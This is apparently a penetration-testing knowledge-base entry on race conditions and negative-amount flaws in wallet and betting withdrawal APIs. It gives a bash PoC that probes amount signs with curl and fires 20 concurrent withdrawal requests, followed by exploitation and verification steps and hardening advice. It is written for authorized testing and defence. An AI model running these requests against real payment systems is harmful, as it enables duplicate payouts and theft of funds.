---
title: Balance Concurrency and Negative Amounts (Race Condition / Amount Sign)
cve: None (business logic)
severity: critical
cvss: 9.0
product: In-house wallet and betting interfaces
versions: Any
ports: 80, 443
keywords: race condition, concurrent withdrawal, negative amount, amount validation, idempotency
entry: Same request fired 20 times concurrently / amount=-100
verified: false
sources: Compiled from public material (business logic class, no CVE)
---

## Fingerprint

- Withdrawal/bet/exchange/credit-transfer endpoints have no idempotency key (no `requestId`/`nonce`); balance is "read-then-write".
- The amount parameter is controlled client-side: `{"amount":100}`; the server only checks "is the balance sufficient".

## Prerequisites

- An authorized test account + a small balance; before concurrency testing, **confirm in advance** whether the site has a member-side "cancel withdrawal / void document" endpoint (needed for zero-exposure verification, see step 1).

## PoC

```bash
# 1) First do low-exposure probing: negative / 0 / tiny values / scientific notation (no payout document created)
for amt in -100 -0.01 0 0.0001 1e-2; do   # 1e3=1000 is a valid positive number and will actually create a large document; for type confusion use the string "1e3"
  curl -s -X POST https://target/api/withdraw/create \
    -H "Authorization: Bearer <token>" -H 'Content-Type: application/json' \
    -d "{\"amount\":$amt,\"bankId\":1}" -o /dev/null -w "amount=$amt → %{http_code}\n"
done

#    After probing you must re-read the document count: query list once before and once after; only if n is unchanged is it "no payout document created"
#    Positive control: with the same balance, fire +100 once more; if it returns "insufficient balance", it's only a balance check and you cannot conclude sign validation is missing

# 2) Concurrency: fire the same withdrawal request 20 times concurrently in one shot (single account, minimal amount) — one wave only; looping/replay/continuous load testing is forbidden
seq 20 | xargs -P 20 -I{} curl -s -o /dev/null -X POST https://target/api/withdraw/create \
  -H "Authorization: Bearer <token>" -H 'Content-Type: application/json' \
  -d '{"amount":10,"bankId":1}'
```

## Exploitation Steps

1. **Low exposure first**: negative/0/scientific notation requires only a few single-shot requests to determine "whether the server validates amount sign and type", creating no payout documents. Only being rejected as "invalid amount" proves sign validation is missing; if it returns "insufficient balance", a positive-number control is needed to distinguish.
2. Then concurrency: record initial balance B0 and document count n0 → fire 20 concurrent requests in one shot → record B1, n1.
3. Verdict (any one holds; fire only one wave of concurrency — looping replay accumulates exposure and triggers risk-control alerts): `n1 - n0 ≥ 2` (multiple withdrawable documents created), the number of deductions in `B0 - B1` ≥ 2 (balance deducted repeatedly), or a negative amount increases the balance.
4. **Exposure = (n1 - n0) × per-document amount − actual expected deduction**; immediately use the member-side "cancel withdrawal" to void the extra documents (if there is no cancel endpoint, **do not run concurrency**; instead gather evidence via the low-exposure negative-amount/idempotency-replay path).
5. "Missing idempotency" can also be proven without any fund movement: send the same `requestId` twice; if both return 2xx and each creates a record, it holds.
6. Evidence: B0/B1, n0/n1, request timestamps; test document IDs and void results.

## Fix and Mitigation (Hardening)

- Idempotency key (unique index on `requestId`) + distributed lock.
- Perform balance operations inside a DB transaction with `SELECT ... FOR UPDATE` or optimistic locking via `version`; deduction and document creation in the same transaction.
- Server-side amount validation: positive number, upper limit, two decimal places; reject scientific notation and string types.

## References

- OWASP WSTG-BUSL-04 (race conditions); OWASP Top 10 A04 Insecure Design.
